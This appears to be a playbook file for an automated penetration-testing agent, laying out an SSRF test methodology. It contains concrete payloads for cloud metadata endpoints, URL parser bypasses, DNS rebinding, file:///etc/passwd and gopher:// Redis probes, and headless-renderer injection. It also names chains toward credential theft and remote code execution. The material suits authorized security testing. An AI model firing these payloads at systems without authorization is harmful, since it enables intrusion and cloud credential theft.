---
name: ssrf
description: SSRF testing for parser-confusion bypasses, redirect chains, DNS rebinding, non-HTTP schemes, and cloud metadata reach
class: ssrf
tier: core
display_name: SSRF (Server-Side Request Forgery - Cloud Metadata, Internal Pivot)
cwe:
- 918
keywords:
- ssrf
- server-side request forgery
- server side request forgery
- metadata injection
- 169.254.169.254
- internal port scan
- internal network access
closure: every URL-fetch sink enforces an allowlist that blocks metadata, RFC1918, and loopback targets on all reachable paths, or the fetch is proven
---
# SSRF (Server-Side Request Forgery — Cloud Metadata, Internal Pivot)

## When this applies

- Any parameter, JSON field, or header that becomes a URL: `url`, `uri`, `link`, `src`, `target`, `callback`, `webhook`, `image`, `feed`, `avatar`, `redirect_uri`, `jwks_uri`, `issuer`.
- A server-side fetcher you cannot see directly: link unfurling, Open Graph previews, screenshot/PDF rendering, image resizing, import-by-URL, RSS/Atom ingestion, webhook delivery, OIDC discovery, SAML metadata.
- A stored destination that fires later: integration endpoint, webhook, monitoring target, backup source, log drain.
- HTML or Markdown that a headless browser renders: invoices, reports, email templates, chat previews.
- File formats that reference remote resources: SVG, PDF, DOCX/XLSX external links, HLS/DASH manifests, ICS calendars.
- Any response that differs in time, size, or error text based on a URL you supplied.

## Mature-program reality

`http://169.254.169.254/latest/meta-data/` as an opening probe is a waste on a cloud-native target: IMDSv2 is default on new AWS launches and returns `401`. The class is not dead, but the ground moved:

- **Validators resolve, fetchers resolve again.** The check happens on the parsed host or on the first DNS answer; the HTTP client resolves independently. That gap is the whole game: DNS rebinding, redirect chains, and TOCTOU between validation and connection.
- **Header and method control is the deciding factor.** GCP needs `Metadata-Flavor: Google`; Azure needs `Metadata: true` and no `X-Forwarded-For`; IMDSv2 needs a `PUT` for a token then a header. A sink that forwards only the URL can never read them — that is a kill, not a "blocked".
- **Non-HTTP schemes survive in old clients.** `gopher://` gives raw TCP to Redis, Memcached, SMTP, and FastCGI. `file://` gives local read on clients that implement it. `dict://`, `ldap://`, `jar://`, `netdoc://` are rarer but cheap to try.
- **Cloud metadata has more than one address.** AWS also answers on `[fd00:ec2::254]` and ECS on `169.254.170.2`; Azure and OCI have their own paths; Alibaba uses `100.100.100.200`; DigitalOcean and Hetzner use their own prefixes. A deny-list that greps `169.254` misses all of them.
- **The internal service is often more valuable than the metadata.** Docker socket, kubelet read-only port, Envoy admin, Consul, etcd, Prometheus, Spring Actuator, an unauthenticated admin panel behind the gateway.
- **Second-order is where mature programs still pay.** A stored webhook URL that validates at save time and fetches at delivery time is a different trust context: the validator may run on a different host, with different DNS, weeks earlier.

## Fingerprint first

1. **Callback reach.** Point the sink at a unique `configure_callback_endpoint` hostname and confirm a hit with `check_callback_hits`. This proves fetch, DNS, and egress in one step. If there is no hit, the sink is either not fetching or egress-filtered — establish which before spending more.
2. **Error and client fingerprint.** Send a URL to a closed port on a host you control and read the error: `Connection refused` vs `timed out` vs `no route to host` tells you the client and the network. The error string often names the library (`urllib`, `Requests`, `HttpClient`, `OkHttp`, `Go-http-client`, `axios`), which tells you which schemes and redirect behaviour to expect.
3. **Redirect behaviour.** Serve a `302` from your host to a second callback host. A hit on the second host proves redirects are followed; a hit only on the first proves they are not, and tells you the validator may be bypassable only by direct parsing tricks.
4. **Header forwarding.** Redirect to a host that echoes request headers back in the body. If the body is reflected into the response, you have header control and GCP/Azure/IMDSv2 are back on the table.

## Test ladder

**Rung 1 — benign internal read.** `http://127.0.0.1:80/`, `http://[::1]/`, `http://0.0.0.0/`, then a known internal-only endpoint. Oracle: a banner, a default page, or an instance-id that only the internal service returns. Proves loopback reach without exfiltrating anything. One instance-id is enough; do not dump credentials to prove reach.

**Rung 2 — metadata with the right shape.** For AWS: `PUT http://169.254.169.254/latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds: 21600`, then `GET /latest/meta-data/instance-id` with the token. For GCP: `http://metadata.google.internal/computeMetadata/v1/instance/id` with `Metadata-Flavor: Google`. For Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` with `Metadata: true`. For OCI probe **both** `http://169.254.169.254/opc/v2/instance/` with `Authorization: Bearer Oracle` and the legacy `http://192.0.0.192/latest/` — probing only one produces a false negative on half the fleet. Oracle: provider JSON or an instance identity document.

**Rung 3 — 401/403 is a partial, not a negative.** A bare GET returning `401` (IMDSv2), `403` (GCP without the flavor header), or `400` (Azure without `Metadata: true`) proves the sink reached link-local and the only missing piece is header or method control. Record it, then try to supply the header through the sink: a JSON body field that becomes a header, a redirect to a host that echoes headers, an upstream that injects them.

**Rung 4 — parser differential, one probe per layer.** There are three parsers: the validator, the resolver, and the connecting client. Send one probe per disagreement:
- Userinfo: `http://expected.com@127.0.0.1/`, `http://expected.com:pass@127.0.0.1/`.
- Fragment/query truncation: `http://127.0.0.1#expected.com`, `http://127.0.0.1?@expected.com`.
- Backslash and scheme-relative: `http://expected.com\@127.0.0.1/`, `//127.0.0.1/`.
- Trailing dot and case: `http://127.0.0.1./`, `http://LOCALHOST/`.
- Encoded delimiters: `%2f`, `%40`, `%23`, double-encoded `%2523`.
- Alternative numeric forms: `http://2130706433/`, `http://0x7f000001/`, `http://017700000001/`, `http://127.1/`.
- IPv6 wrappers: `http://[::ffff:127.0.0.1]/`, `http://[::ffff:169.254.169.254]/`, `http://[64:ff9b::a9fe:a9fe]/` (NAT64), `http://[2002:a9fe:a9fe::]/` (6to4), `http://[fd00:ec2::254]/`.
- Unicode: `http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/`, fullwidth digits, U+3002 ideographic full stop.
Read the error: if it echoes the literal, the validator string-compares; if it echoes `127.0.0.1`, it resolved and compared — and you are attacking the resolver next, not the parser.

**Rung 5 — redirect chain.** Allowlist `https://expected.com/*`, then find an open redirect on that host and supply `https://expected.com/redirect?url=http://169.254.169.254/`. Oracle: the fetcher follows the `302` without re-validating the destination. Proves the allowlist is checked once, at the first hop. This is the most reliable bypass against a modern allowlist and the cheapest to test if an open redirect already exists on the allowlisted domain.

**Rung 6 — DNS rebinding.** Only worth running once you have confirmed IP-based validation (the error shows a resolved address, or a literal IP is blocked while the same IP behind a hostname is not). Use a controlled domain with a very low TTL that alternates between a public address you own and `127.0.0.1` / `169.254.169.254`. Oracle: the first request fetches your server, the second fetches internal. Proves TOCTOU between check and connect. Note that many resolvers cache; repeat until the rebind lands.

**Rung 7 — non-HTTP schemes.** `file:///etc/passwd`, `file:///c:/windows/win.ini`, `gopher://127.0.0.1:6379/_INFO%0d%0a`, `dict://127.0.0.1:11211/stat`. Oracle: file content, a Redis banner, or a Memcached stat block. Proves the client implements more than HTTP. If `file://` is blocked, do not conclude the sink is safe: the same client may still speak `gopher://`.

**Rung 8 — headless browser and document renderers.** Inject `<iframe src="http://169.254.169.254/latest/meta-data/">`, `<img src=...>`, `<link rel="attachment" href="file:///etc/passwd">`, or a `<script>` that fetches and writes the response into the rendered PDF. Oracle: metadata or file content visible in the generated PDF/image. Proves the renderer has network and file access beyond the app's own fetcher.

**Rung 9 — internal service read.** Only after reach is proven: kubelet `http://127.0.0.1:10255/pods`, Docker `http://127.0.0.1:2375/v1.24/containers/json`, Elasticsearch `/_cat/indices`, Consul `/v1/agent/self`, Envoy `:15000/server_info`, Actuator `/actuator/env`. Oracle: a service-specific JSON shape. Proves pivot value and sets severity.

Stop rules: no callback and no differential after rungs 1 and 2 means the sink is egress-filtered or not fetching. Record it and stop; do not grind encodings against a sink that never leaves the host.

## Verification discipline

- External fetch is not SSRF. The baseline is the sink fetching a public URL you control; the probe is the same sink fetching an internal address. The finding is the difference.
- For blind SSRF, the control is a closed port and a filtered address on the same host: open responds fast, closed refuses fast, filtered times out. Three points make a port scan; one point makes a guess.
- The callback must originate from the target's egress, not your browser, a link-preview bot, or a corporate proxy. Compare the source IP and the timing to the request that triggered it.
- A stored destination that validates and never fires is a validation bug at medium severity. Prove delivery before claiming high.
- State whether the sink forwards headers. It decides whether GCP/Azure/IMDSv2 were ever readable, and therefore whether "no metadata" means blocked or unreachable.
- If you prove loopback, state whether IPv6, 6to4, and NAT64 forms were also refused. A v4-only guard is a bypass waiting to happen and belongs in remediation.
- Never read `security-credentials` to prove reach. An instance-id proves the same thing and keeps the report inside the authorization boundary.

## Evidence to file

- Baseline exchange ID (public URL) and probe exchange ID (internal target), plus the callback hit with timestamp and source IP.
- The exact URL, method, headers, and body field that carried it.
- The response fragment that only the internal service could produce: instance-id, provider JSON, service banner, file line.
- For blind SSRF: the timing distribution across open, closed, and filtered ports, and the boolean differential.
- For stored destinations: the save request, the delivery request, and the event that triggered it.
- The bypass mechanism in one line: `allowlist checked at hop 1, redirect followed to hop 2`.

## Dead ends

- Bare `169.254.169.254/latest/meta-data/` as the first probe. It returns `401` on IMDSv2 and tells you nothing you did not already know.
- Decimal, hex, and octal IPs against a validator that calls `inet_pton`. One probe to classify the validator, then stop.
- `file://` against Java `HttpURLConnection` or default OkHttp. Neither implements it; probe once on a JVM target, then move to `gopher://`.
- `http://localhost` as the only loopback probe. `/etc/hosts`, container DNS, and IPv6 make it unreliable; always pair it with `127.0.0.1`, `[::1]`, and `0.0.0.0`.
- Assuming a `403` means the target is safe. A `403` from a metadata endpoint is reach plus a missing header.
- Discarding error bodies. An "empty" 404 often carries the provider marker or a stack trace. Replay every negative with the body preserved before recording it.
- Reporting "the server fetched example.com" as SSRF. That is the feature.

## Chain opportunities

- `ssrf_reach` — proven internal connectivity; chains into metadata credential theft (`cloud_iam_credential`), internal admin access (`bfla`), and service exploitation.
- `ssrf_header_control` — the sink forwards method and headers; chains into IMDSv2 token theft and GCP/Azure identity token issuance.
- `ssrf_gopher` — raw TCP; chains into Redis RCE, Memcached poisoning, SMTP injection, and FastCGI code execution.
- `ssrf_renderer` — headless browser or document converter; chains into local file read and into `xss` when the rendered output is served back.
- `webhook_destination` — a stored internal URL that fires on an event; chains into blind internal recon and, with a redirect, into full SSRF.

Call `synthesize_attack_chains` only after reach is proven. A parser bypass with no internal response is a filter-bypass primitive, not an SSRF.
